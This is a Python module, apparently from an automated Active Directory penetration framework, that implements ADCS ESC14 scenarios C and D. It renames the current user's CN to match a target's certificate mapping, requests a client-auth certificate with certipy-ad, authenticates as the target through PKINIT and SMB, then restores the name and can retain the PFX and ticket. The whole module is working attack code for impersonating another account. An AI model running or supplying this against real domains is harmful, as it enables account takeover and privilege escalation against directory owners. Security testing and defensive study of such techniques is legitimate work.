"""ESC14 C/D subject mapping through a reversible user ModifyDN rename."""
from __future__ import annotations

import re

from ..recommend import values
from .adcs_esc14_subject import (
    _ADCSESC14SubjectExecutor, _ISSUER_SUBJECT, _SUBJECT, _SUBJECT_ONLY,
)
from .base import StepRecord, redact_argv


_GUID = re.compile(r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$", re.I)


class _ADCSESC14UserSubjectExecutor(_ADCSESC14SubjectExecutor):
    """Rename only the current user's simple CN RDN, then restore it exactly."""

    source_description = "user CN/name"
    credential_error = "user_credential_required"
    source_unreadable_error = "user_cn_unreadable_or_unsafe"
    source_already_error = "user_cn_already_matches"
    source_unconfirmed_error = "esc14_subject_user_rename_unconfirmed"
    source_restore_error = "esc14_subject_user_rename_restore_unverified"
    source_write_op = "esc14_subject_user_rename"
    source_step_suffix = "user_cn"
    verified_recipe = True  # both user variants proved through ordinary operator CLI
    recipe_ref = (
        "existing subject target mapping -> reversible user ModifyDN rename "
        "-> no-SID client-auth certificate -> target PKINIT and ticket login "
        "-> exact user CN/name restore"
    )

    def param_specs(self, ctx, finding):
        specs = super().param_specs(ctx, finding)
        for spec in specs:
            if spec.name == "template":
                spec.description = "No-SID client-auth template whose user subject CN follows the directory name."
        return specs

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"read existing {self.scenario} mapping on {v['target_account']} and current user CN/name",
            "temporarily rename current user to the mapped CN; verify CN, name, DN and GUID",
            f"certipy-ad req -ca {v['ca']} -template {v['template']} -target {v['ca_host']}",
            "require exact subject and issuer (when mapped), client auth, no SID/UPN",
            f"certipy-ad auth as {v['target_account']}; cache-backed SMB on {v['reauth_target']}",
            "restore exact prior user CN/name and destroy temporary bearer files",
            ("privately retain proved PFX and ticket" if ctx.config.retain_access
             else "privately hand off target ticket only"),
        ]

    def _identity_eligible(self, ctx, auth):
        return auth is not None and not auth[0].endswith("$")

    def _read_source(self, ctx, auth, account, steps, label):
        row = self._read_object(ctx, auth, account,
                                ["sAMAccountName", "objectClass", "cn", "name", "objectGUID"],
                                steps, label)
        if row is None:
            return False, None
        classes = row.get("objectClass") or []
        if (not isinstance(classes, list)
                or "user" not in {str(item).casefold() for item in classes}
                or "computer" in {str(item).casefold() for item in classes}):
            return False, None
        cn, name, dn, guid = (row.get("cn"), row.get("name"),
                              row.get("distinguishedName"), row.get("objectGUID"))
        if (not isinstance(cn, str) or not _SUBJECT.fullmatch("CN=" + cn)
                or name != cn or not isinstance(dn, str)
                or not dn.casefold().startswith(("CN=" + cn + ",").casefold())
                or not isinstance(guid, str) or not _GUID.fullmatch(guid)):
            return False, None
        parent = dn.split(",", 1)[1]
        domain_dn = ",".join("DC=" + part for part in ctx.config.domain.split("."))
        folded_parent, folded_domain = parent.casefold(), domain_dn.casefold()
        if folded_parent != folded_domain and not folded_parent.endswith("," + folded_domain):
            return False, None
        return True, {"cn": cn, "name": name, "dn": dn,
                      "parent": parent, "guid": guid}

    def _source_matches(self, current, mapped, baseline=None):
        if not isinstance(current, dict) or not isinstance(baseline, dict):
            return False
        return (current["cn"].casefold() == mapped.casefold()
                and current["name"].casefold() == mapped.casefold()
                and current["dn"].casefold()
                == ("CN=" + mapped + "," + baseline["parent"]).casefold()
                and current["parent"] == baseline["parent"]
                and current["guid"] == baseline["guid"])

    def _set_source(self, ctx, auth, account, value, steps, label, *, expected=None):
        desired = value["cn"] if isinstance(value, dict) else value
        if (not isinstance(expected, dict) or not isinstance(desired, str)
                or not _SUBJECT.fullmatch("CN=" + desired)):
            steps.append(StepRecord(label, False, [], None))
            return False
        new_dn = "CN=" + desired + "," + expected["parent"]
        argv = [*self._bloody(ctx, auth), "set", "object", expected["dn"],
                "distinguishedName", "-v", new_dn]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        ok = res.returncode == 0 and not res.error and not res.timed_out
        steps.append(StepRecord(label, ok, redact_argv(argv), res.returncode))
        return ok


class ADCSESC14UserIssuerSubjectExecutor(_ADCSESC14UserSubjectExecutor):
    technique = "ADCS-ESC14-C-USER"
    mapping_pattern = _ISSUER_SUBJECT
    scenario = "C"


class ADCSESC14UserSubjectOnlyExecutor(_ADCSESC14UserSubjectExecutor):
    technique = "ADCS-ESC14-D-USER"
    mapping_pattern = _SUBJECT_ONLY
    scenario = "D"
